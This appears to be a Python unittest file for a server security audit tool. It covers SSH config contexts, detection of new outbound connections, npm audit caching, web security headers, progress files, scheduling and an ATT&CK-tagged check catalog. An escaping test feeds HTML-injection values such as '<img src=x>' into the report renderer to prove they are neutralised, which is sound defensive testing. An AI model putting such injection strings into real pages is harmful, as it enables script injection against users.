    def test_incomplete_context_evaluation_skips(self):
        self.setup_ssh(self.secure)
        result, _ = self.audit(lambda args, **kw: (0, "" if "-C" in args and "addr=192.0.2.1" in args[-1] else self.secure))
        self.assertIsInstance(result, ca.Skip)
        self.assertIn("did not return complete settings", str(result))

    def test_no_match_and_successful_override_free_samples_can_pass(self):
        self.setup_ssh("# Comments can mention Match all\n", ("unrelated.conf", "Match Address 192.0.2.0/24\n"))
        (findings, metrics), _ = self.audit(lambda *a, **kw: (0, self.secure))
        self.assertFalse(findings)
        self.assertEqual(metrics["connection samples evaluated"], metrics["connection samples attempted"])

    def test_explicit_context_evaluated_without_exposing_connection_details_in_report(self):
        self.setup_ssh("Match Address 203.0.113.5\n")
        instance = {"user": "operator", "host": "admin.example", "addr": "203.0.113.5", "laddr": "203.0.113.22", "lport": 2022}
        def reply(args, **kwargs):
            matching = "-C" in args and "addr=203.0.113.5" in args[-1] and "lport=2022" in args[-1]
            return 0, self.secure.replace("kbdinteractiveauthentication no", "kbdinteractiveauthentication yes") if matching else self.secure
        (findings, _), _ = self.audit(reply, ssh_contexts=[instance])
        self.assertIn("configured context 1", findings[0]["detail"])
        self.assertNotIn(instance["addr"], findings[0]["detail"])


class StandaloneEscaping(unittest.TestCase):
    def test_summary_title_and_footer_escape_payload_values(self):
        payload = {"instance": "local", "time": "now", "digest": "<img src=x>",
                   "summary": {"overall": "</title><x>", "grade": "<b>"}}
        rendered = ca.render_standalone(payload)
        self.assertIn("&lt;/title&gt;&lt;x&gt; &lt;b&gt;</title>", rendered)
        self.assertIn("sha256 &lt;img src=x&gt;", rendered)


# --------------------------------------------------------------------------- 1.3.1 fixes

SS_LISTEN = """LISTEN 0      4096   0.0.0.0:22   0.0.0.0:*
LISTEN 0      4096   0.0.0.0:443  0.0.0.0:*
LISTEN 0      511    127.0.0.1:3001 0.0.0.0:*
LISTEN 0      4096      [::]:443     [::]:*
"""
SS_EST = """0 0 203.0.113.5:443 185.220.101.4:51234 users:(("caddy",pid=811,fd=12))
0 0 [::ffff:203.0.113.5]:443 [::ffff:185.220.101.9]:40022 users:(("caddy",pid=811,fd=14))
0 36 203.0.113.5:22 198.51.100.7:60122 users:(("sshd-session",pid=9001,fd=4))
0 0 203.0.113.5:41822 140.82.112.3:443 users:(("git-remote-http",pid=77,fd=3))
0 0 203.0.113.5:52010 [2606:4700::6810:84e5]:443 users:(("bun",pid=55,fd=20))
0 0 127.0.0.1:3001 127.0.0.1:49152 users:(("bun",pid=55,fd=21))
0 0 10.0.0.2:41000 10.0.0.9:5432 users:(("bun",pid=55,fd=22))
"""


class Egress(unittest.TestCase):
    def test_listening_ports(self):
        self.assertEqual(ca.listening_ports(SS_LISTEN), {22, 443, 3001})

    def test_inbound_connections_are_not_outbound(self):
        out = ca.outbound_connections(SS_EST, ca.listening_ports(SS_LISTEN))
        self.assertEqual(out, {"140.82.112.3:443": "git-remote-http", "2606:4700::6810:84e5:443": "bun"})
        self.assertFalse(any(v in ("caddy", "sshd-session") for v in out.values()))

    def test_without_listener_list_everything_public_counts(self):
        out = ca.outbound_connections(SS_EST, set())
        self.assertIn("185.220.101.4:51234", out)
        self.assertIn("185.220.101.9:40022", out)  # IPv4-mapped peers are unwrapped
        self.assertNotIn("10.0.0.9:5432", out)

    def test_t_egress_reports_only_new_outbound(self):
        def fake_run(cmd, timeout=60, env=None):
            return 0, SS_LISTEN if "-tln" in cmd else SS_EST
        ctx = ca.Ctx({"egress_allow_hosts": []}, {"egress": ["140.82.112.3:443"]})
        with mock.patch.object(ca, "run", fake_run):
            f, m = ca.t_egress(ctx)
        self.assertEqual([x["title"] for x in f], ["New outbound connection to 2606:4700::6810:84e5:443"])
        self.assertEqual(m["external connections"], 2)


class NpmCache(unittest.TestCase):
    def test_cache_in_state_dir(self):
        with tempfile.TemporaryDirectory() as state:
            d = ca.npm_cache_dir(state)
            self.assertEqual(d, os.path.join(state, "npm-cache"))
            cmd = ca.npm_audit_cmd("/srv/app", d)
            self.assertEqual(cmd[-2:], ["--cache", d])
            self.assertIn("--omit=dev", cmd)
            env = ca.npm_env(d)
            self.assertEqual(env["npm_config_cache"], d)
            self.assertEqual(env["npm_config_update_notifier"], "false")
            self.assertTrue(env["npm_config_logs_dir"].startswith(d))

    @unittest.skipIf(hasattr(os, "geteuid") and os.geteuid() == 0, "root can write anywhere")
    def test_falls_back_to_temp_when_state_is_read_only(self):
        with tempfile.TemporaryDirectory() as state:
            os.chmod(state, 0o500)
            try:
                d = ca.npm_cache_dir(state)
            finally:
                os.chmod(state, 0o700)
            self.assertTrue(d.startswith(tempfile.gettempdir()))
            self.assertTrue(os.access(d, os.W_OK))

    def test_t_deps_passes_cache_to_npm(self):
        calls = []
        def fake_run(cmd, timeout=60, env=None):
            calls.append((cmd, env))
            return 1, json.dumps({"metadata": {"vulnerabilities": {"high": 1}}, "vulnerabilities": {
                "zod": {"severity": "high", "via": [{"title": "Zod can exhaust memory"}], "range": "<3.22.3"}}})
        with tempfile.TemporaryDirectory() as app, tempfile.TemporaryDirectory() as state:
            with open(os.path.join(app, "package-lock.json"), "w") as fh:
                fh.write("{}")
            with mock.patch.object(ca, "IS_ROOT", False), mock.patch.object(ca, "run", fake_run), mock.patch.object(ca, "STATE_DIR", state), \
                    mock.patch.object(ca.shutil, "which", lambda x: "/usr/bin/npm"):
                f, m = ca.t_deps(ca.Ctx({"app_dirs": [app]}, {}))
            (cmd, env), = calls
            self.assertIn(os.path.join(state, "npm-cache"), cmd)
            self.assertEqual(env["npm_config_cache"], os.path.join(state, "npm-cache"))
            self.assertEqual(f[0]["title"], "zod: Zod can exhaust memory")

    def test_privileged_runner_does_not_invoke_package_manager(self):
        with mock.patch.object(ca, "IS_ROOT", True), mock.patch.object(ca, "run") as run:
            with self.assertRaisesRegex(ca.Skip, "unprivileged"):
                ca.t_deps(ca.Ctx({"app_dirs": ["/srv/app"]}, {}))
            run.assert_not_called()


class WebHeaders(unittest.TestCase):
    FULL = {"Content-Security-Policy": "default-src 'self'", "Strict-Transport-Security": "max-age=31536000",
            "X-Content-Type-Options": "nosniff", "Referrer-Policy": "no-referrer"}

    def titles(self, hdrs, relay=False):
        return {f["title"]: f["severity"] for f in ca.header_findings("shop.example", hdrs, relay)}

    def test_all_headers_present(self):
        self.assertEqual(self.titles(self.FULL), {})

    def test_report_only_csp_is_partial(self):
        h = dict(self.FULL)
        h["Content-Security-Policy-Report-Only"] = h.pop("Content-Security-Policy")
        t = self.titles(h)
        self.assertEqual(t, {"shop.example: content-security-policy header is in report-only mode": "low"})
        f = ca.header_findings("shop.example", h)[0]
        self.assertIn("enforced", f["fix"])
        self.assertEqual(ca.tag(f, "web")["owasp"], ["A02:2025"])

    def test_missing_csp_is_still_medium(self):
        h = dict(self.FULL)
        del h["Content-Security-Policy"]
        self.assertEqual(self.titles(h), {"shop.example: no content-security-policy header": "medium"})

    def test_relay_host_needs_no_csp_or_referrer(self):
        h = {"Strict-Transport-Security": "max-age=31536000"}
        self.assertEqual(self.titles(h, relay=True), {"shop.example: no x-content-type-options header": "low"})

    def test_relay_detection(self):
        nip11 = json.dumps({"name": "r", "supported_nips": [1, 11], "software": "strfry"})
        self.assertTrue(ca.is_relay_host("relay.shop.example", get=lambda *a, **k: 1 / 0))
        self.assertTrue(ca.is_relay_host("r.example", get=lambda u, accept=None: (200, {"Content-Type": "application/nostr+json"}, nip11)))
        self.assertFalse(ca.is_relay_host("shop.example", get=lambda u, accept=None: (200, {"Content-Type": "text/html"}, "<html>")))
        self.assertFalse(ca.is_relay_host("shop.example", get=lambda u, accept=None: (200, {}, '{"name": "shop"}')))
        def boom(u, accept=None):
            raise OSError("down")
        self.assertFalse(ca.is_relay_host("shop.example", get=boom))

    def test_t_web_skips_csp_on_relay_and_sends_nip11_accept(self):
        seen = []
        def fake_get(url, timeout=8, accept=None):
            seen.append((url, accept))
            if url.rstrip("/").endswith(("relay.example", "shop.example")) and accept == "application/nostr+json":
                if "relay" in url:
                    return 200, {"Content-Type": "application/nostr+json"}, '{"supported_nips": [1]}'
                return 200, {"Content-Type": "text/html"}, "<html></html>"
            if url in ("https://shop.example", "https://nostr-relay.example"):
                return 200, {"Strict-Transport-Security": "max-age=1", "X-Content-Type-Options": "nosniff",
                             "Content-Security-Policy-Report-Only": "default-src 'self'", "Content-Type": "text/html"}, ""
            return 404, {}, ""
        with mock.patch.object(ca, "_get", fake_get):
            f, m = ca.t_web(ca.Ctx({"domains": ["shop.example", "nostr-relay.example"]}, {}))
        titles = {x["title"]: x["severity"] for x in f}
        self.assertEqual(titles["shop.example: content-security-policy header is in report-only mode"], "low")
        self.assertEqual(titles["shop.example: no referrer-policy header"], "low")
        self.assertFalse(any(t.startswith("nostr-relay.example") for t in titles), titles)
        self.assertEqual(m["relay-only hosts"], 1)
        self.assertIn(("https://shop.example", "application/nostr+json"), seen)


if __name__ == "__main__":
    unittest.main()


# --------------------------------------------------------------------------- 1.3.2 progress file

def read_json(path):
    with open(path) as f:
        return json.load(f)


PROGRESS_KEYS = {"run_id", "scope", "state", "started_at", "updated_at", "total", "done", "current_id", "current_name",
                 "completed_ids"}


class ProgressFile(unittest.TestCase):
    def test_path_defaults_next_to_publish(self):
        self.assertEqual(ca.progress_path("/srv/data/ca/latest.json"), "/srv/data/ca/progress.json")
        self.assertEqual(ca.progress_path("/srv/data/ca/outside.json", "/srv/data/ca/outside-progress.json"),
                         "/srv/data/ca/outside-progress.json")
        self.assertIsNone(ca.progress_path(None))

    def test_steps_and_finish(self):
        with tempfile.TemporaryDirectory() as d:
            path = os.path.join(d, "progress.json")
            t = [1000.0]
            p = ca.Progress(path, "20261129-060000", 3, "full", clock=lambda: t[0])
            p.start()
            first = read_json(path)
            self.assertEqual(first, {"run_id": "20261129-060000", "scope": "full", "state": "running", "started_at": 1000,
                                     "updated_at": 1000, "total": 3, "done": 0, "current_id": None, "current_name": None,
                                     "completed_ids": []})
            t[0] = 1042.0
            p.step(1, "deps", "App dependencies")
            mid = read_json(path)
            self.assertEqual((mid["done"], mid["current_id"], mid["current_name"], mid["updated_at"]),
                             (1, "deps", "App dependencies", 1042))
            p.finish()
            end = read_json(path)
            self.assertEqual((end["state"], end["done"], end["current_id"]), ("done", 3, None))
            self.assertEqual(os.listdir(d), ["progress.json"])  # atomic: no .tmp left behind
            self.assertEqual(oct(os.stat(path).st_mode & 0o777), "0o640")

    def test_failed_keeps_count(self):
        with tempfile.TemporaryDirectory() as d:
            path = os.path.join(d, "progress.json")
            p = ca.Progress(path, "r", 5, "full")
            p.step(2, "secrets", "Secrets in plain text")
            p.finish("failed")
            data = read_json(path)
            self.assertEqual((data["state"], data["done"]), ("failed", 2))

    def test_write_errors_never_stop_the_audit(self):
        with tempfile.TemporaryDirectory() as d:
            blocker = os.path.join(d, "file")
            open(blocker, "w").close()
            p = ca.Progress(os.path.join(blocker, "progress.json"), "r", 1, "full")  # parent is a file
            p.start()
            p.finish()

    def _main(self, argv, run_audit=None):
        writes = []
        real = ca.write_private

        def spy(path, data, owner=None):
            if path.endswith("progress.json"):
                writes.append(json.loads(data))
            real(path, data, owner)
        patches = [mock.patch.object(ca, "write_private", spy), mock.patch.object(sys, "argv", ["security_audit.py"] + argv),
                   mock.patch.object(ca, "STATE_DIR", ca.STATE_DIR), mock.patch.object(ca.signal, "signal")]
        if run_audit:
            patches.append(mock.patch.object(ca, "run_audit", run_audit))
        for p in patches:
            p.start()
        try:
            code = ca.main()
        finally:
            for p in reversed(patches):
                p.stop()
        return code, writes

    def test_main_writes_progress_before_each_test_and_done_last(self):
        fake = [("alpha", lambda ctx: ([ca.F("high", "Leaked " + "nsec1" + "q" * 58, "secret detail")], {}), "Alpha", "Host",
                 "x", 1, 1, 90, 0.1, ""),
                ("beta", lambda ctx: ([], {}), "Beta check", "Host", "x", 1, 1, 90, 0.1, "")]
        with tempfile.TemporaryDirectory() as d, mock.patch.object(ca, "TESTS", fake):
            pub = os.path.join(d, "pub", "latest.json")
            code, writes = self._main(["--state", os.path.join(d, "state"), "--publish", pub, "--quiet"])
            self.assertIn(code, (0, 1, 2))
            self.assertEqual([(w["state"], w["done"], w["current_id"]) for w in writes],
                             [("running", 0, None), ("running", 0, "alpha"), ("running", 1, "beta"), ("done", 2, None)])
            self.assertEqual([w["completed_ids"] for w in writes], [[], [], ["alpha"], ["alpha", "beta"]])
            for w in writes:
                self.assertEqual(set(w), PROGRESS_KEYS)
            with open(os.path.join(d, "pub", "progress.json")) as f:
                text = f.read()
            self.assertNotIn("nsec1", text)
            self.assertNotIn("Leaked", text)
            report = read_json(pub)
            self.assertEqual(writes[-1]["run_id"], report["run_id"])
            self.assertEqual(writes[-1]["total"], 2)

    def test_main_marks_a_crash_failed(self):
        def boom(cfg, only=None, quiet=False, progress=None):
            progress(0, "ports", "Open ports")
            raise RuntimeError("disk on fire")
        with tempfile.TemporaryDirectory() as d:
            pub = os.path.join(d, "latest.json")
            with self.assertRaises(RuntimeError):
                self._main(["--state", d, "--publish", pub, "--only", "ports", "--quiet"], run_audit=boom)
            data = read_json(os.path.join(d, "progress.json"))
            self.assertEqual((data["state"], data["done"], data["total"]), ("failed", 0, 1))
            self.assertEqual(data["completed_ids"], [])  # the test that crashed never finished
            self.assertFalse(os.path.exists(pub))

    def test_custom_progress_path_for_outside(self):
        with tempfile.TemporaryDirectory() as d, mock.patch.object(ca, "TESTS", [
                ("tls", lambda ctx: ([], {}), "TLS certificates", "Web", "x", 1, 1, 90, 0.1, "")]):
            pub = os.path.join(d, "outside.json")
            prog = os.path.join(d, "outside-progress.json")
            with mock.patch.object(ca, "reckless_outside_config", lambda domain, cfg: None):
                self._main(["--outside", "shop.example", "--state", d, "--publish", pub, "--progress", prog, "--quiet"])
            data = read_json(prog)
            self.assertEqual((data["scope"], data["state"], data["total"]), ("outside", "done", 1))
            self.assertFalse(os.path.exists(os.path.join(d, "progress.json")))

    def test_no_progress_without_publish(self):
        with tempfile.TemporaryDirectory() as d, mock.patch.object(ca, "TESTS", [
                ("beta", lambda ctx: ([], {}), "Beta", "Host", "x", 1, 1, 90, 0.1, "")]):
            _, writes = self._main(["--state", d, "--quiet"])
            self.assertEqual(writes, [])


# --------------------------------------------------------------------------- 1.3.3 --when-due schedule
DAY = 86400


class WhenDue(unittest.TestCase):
    def _schedule(self, d, content):
        path = os.path.join(d, "schedule.json")
        with open(path, "w") as f:
            f.write(content if isinstance(content, str) else json.dumps(content))
        return path

    def test_frequency_reads_the_file_and_defaults_to_weekly(self):
        with tempfile.TemporaryDirectory() as d:
            for freq in ("daily", "weekly", "monthly"):
                self.assertEqual(ca.schedule_frequency(self._schedule(d, {"frequency": freq})), freq)
            self.assertEqual(ca.schedule_frequency(os.path.join(d, "missing.json")), "weekly")
            self.assertEqual(ca.schedule_frequency(self._schedule(d, "{not json")), "weekly")
            self.assertEqual(ca.schedule_frequency(self._schedule(d, {"frequency": "hourly"})), "weekly")
            self.assertEqual(ca.schedule_frequency(self._schedule(d, ["daily"])), "weekly")
            self.assertEqual(ca.schedule_frequency(self._schedule(d, {"frequency": ["daily"]})), "weekly")
            self.assertEqual(ca.schedule_frequency(self._schedule(d, {"frequency": "daily", "padding": " " * 1024})), "weekly")
            target = self._schedule(d, {"frequency": "daily"})
            link = os.path.join(d, "schedule-link.json")
            os.symlink(target, link)
            self.assertEqual(ca.schedule_frequency(link), "weekly")
            fifo = os.path.join(d, "schedule-fifo.json")
            os.mkfifo(fifo)
            self.assertEqual(ca.schedule_frequency(fifo), "weekly")

    def test_due_by_interval_with_an_hour_of_slack(self):
        now = 1_800_000_000
        with tempfile.TemporaryDirectory() as d:
            daily = self._schedule(d, {"frequency": "daily"})
            self.assertFalse(ca.is_due(daily, [{"ts": now - 20 * 3600}], now))
            self.assertTrue(ca.is_due(daily, [{"ts": now - 23.5 * 3600}], now))  # within the slack
            weekly = self._schedule(d, {"frequency": "weekly"})
            self.assertFalse(ca.is_due(weekly, [{"ts": now - 6 * DAY}], now))
            self.assertTrue(ca.is_due(weekly, [{"ts": now - 7 * DAY + 1800}], now))
            monthly = self._schedule(d, {"frequency": "monthly"})
            self.assertFalse(ca.is_due(monthly, [{"ts": now - 20 * DAY}], now))
            self.assertTrue(ca.is_due(monthly, [{"ts": now - 30 * DAY}], now))

    def test_missing_schedule_means_weekly(self):
        now = 1_800_000_000
        with tempfile.TemporaryDirectory() as d:
            missing = os.path.join(d, "nope.json")
            self.assertFalse(ca.is_due(missing, [{"ts": now - 3 * DAY}], now))
            self.assertTrue(ca.is_due(missing, [{"ts": now - 7 * DAY}], now))

    def test_no_history_is_due_and_only_runs_dont_count(self):
        now = 1_800_000_000
        with tempfile.TemporaryDirectory() as d:
            daily = self._schedule(d, {"frequency": "daily"})
            self.assertTrue(ca.is_due(daily, [], now))
            self.assertTrue(ca.is_due(daily, [{"ts": now - 60, "only": True}, {"ts": now - 2 * DAY}], now))
            self.assertTrue(ca.is_due(daily, [{"ts": "soon"}, {"overall": 80}], now))
            # The newest full run wins, whatever the order (a manual run counts).
            self.assertFalse(ca.is_due(daily, [{"ts": now - 60}, {"ts": now - 5 * DAY}], now))

    def _main(self, argv):
        with mock.patch.object(sys, "argv", ["security_audit.py"] + argv), \
                mock.patch.object(ca, "STATE_DIR", ca.STATE_DIR), mock.patch.object(ca.signal, "signal"), \
                mock.patch.object(ca, "TESTS", [("beta", lambda ctx: ([], {}), "Beta", "Host", "x", 1, 1, 90, 0.1, "")]):
            return ca.main()

    def test_not_due_exits_quietly_without_touching_anything(self):
        with tempfile.TemporaryDirectory() as d:
            state, pub = os.path.join(d, "state"), os.path.join(d, "pub", "latest.json")
            os.makedirs(state)
            ca.save_json(os.path.join(state, "history.json"), [{"ts": time.time() - 3600}])
            sched = self._schedule(d, {"frequency": "weekly"})
            with mock.patch.object(ca, "run_audit", side_effect=AssertionError("must not run")), \
                    mock.patch("sys.stdout") as out:
                self.assertEqual(self._main(["--state", state, "--publish", pub, "--when-due", sched]), 0)
            out.write.assert_not_called()
            self.assertFalse(os.path.exists(pub))
            self.assertFalse(os.path.exists(os.path.join(d, "pub", "progress.json")))
            self.assertEqual(len(ca.load_json(os.path.join(state, "history.json"), [])), 1)

    def test_due_runs_and_records_a_full_run(self):
        with tempfile.TemporaryDirectory() as d:
            state, pub = os.path.join(d, "state"), os.path.join(d, "pub", "latest.json")
            os.makedirs(state)
            ca.save_json(os.path.join(state, "history.json"), [{"ts": time.time() - 2 * DAY, "overall": 80, "categories": {}, "tests": {}, "sev": {}, "fkeys": []}])
            sched = self._schedule(d, {"frequency": "daily"})
            self._main(["--state", state, "--publish", pub, "--when-due", sched, "--quiet"])
            self.assertTrue(os.path.exists(pub))
            history = ca.load_json(os.path.join(state, "history.json"), [])
            self.assertEqual(len(history), 2)
            self.assertFalse(history[-1]["only"])
            self.assertFalse(ca.is_due(sched, history, time.time()))


class Catalog(unittest.TestCase):
    """The list of checks the Security page shows (1.4.1): one source of truth in TESTS and the kind mapping."""

    def test_checks_json_matches_the_scanner(self):
        with open(os.path.join(HERE, "checks.json")) as f:
            committed = json.load(f)
        self.assertEqual(committed, ca.catalog(), "run: python3 security_audit.py --catalog > checks.json")

    def test_every_test_has_a_known_kind_and_its_fields(self):
        cat = ca.catalog()["checks"]
        self.assertEqual([c["id"] for c in cat], [t[0] for t in ca.TESTS])
        for c in cat:
            self.assertIn(c["kind"], ca.KINDS, c["id"])
            self.assertIn(c["area"], ca.CATEGORIES, c["id"])
            self.assertTrue(c["purpose"] and c["name"], c["id"])
            for a in c["attack"]:
                self.assertRegex(a, r"^T\d{4}(\.\d{3})?$")

    def test_kind_mapping(self):
        self.assertEqual(ca.test_kind("ports", "Network", "Live scan"), "exposure")
        self.assertEqual(ca.test_kind("web", "Web", "Network probe"), "exposure")
        self.assertEqual(ca.test_kind("ssh", "Host", "Configuration check"), "config")
        self.assertEqual(ca.test_kind("integrity", "Software", "Diff against baseline"), "integrity")
        self.assertEqual(ca.test_kind("disk", "Resilience", "Configuration check"), "resilience")  # area beats type
        self.assertEqual(ca.test_kind("egress", "Network", "Diff against baseline"), "privacy")  # test beats both
        self.assertEqual(ca.test_kind("new", "Host", "Something new"), "security")  # unknown type

    def test_outside_checks_are_marked(self):
        self.assertEqual([c["id"] for c in ca.catalog()["checks"] if c["outside"]], ["nostr", "tls", "web"])  # in TESTS order

    def test_attack_ids_cover_the_tags_and_skip_mitigations(self):
        self.assertEqual(ca.test_attack("ports"), ["T1190"])  # M1037 is a mitigation, not a technique
        self.assertEqual(ca.test_attack("disk"), [])
        self.assertEqual(len(ca.test_attack("ssh")), len(set(ca.test_attack("ssh"))))

    def test_inline_attack_ids_are_all_listed(self):
        import inspect
        used = set(re.findall(r"T\d{4}(?:\.\d{3})?", inspect.getsource(ca.scan_persistence)))
        self.assertTrue(used)
        self.assertEqual(used - set(ca.ATTACK_INLINE["persistence"]), set())

    def test_results_carry_kind_and_attack(self):
        results, _ = ca.demo_results()
        by = {r["id"]: r for r in results}
        self.assertEqual((by["ports"]["kind"], by["ports"]["attack"]), ("exposure", ["T1190"]))
        self.assertEqual(by["backups"]["kind"], "resilience")

    def test_catalog_flag_prints_it(self):
        out = subprocess.run([sys.executable, os.path.join(HERE, "security_audit.py"), "--catalog"], capture_output=True, text=True)
        self.assertEqual(out.returncode, 0)
        self.assertEqual(json.loads(out.stdout), ca.catalog())
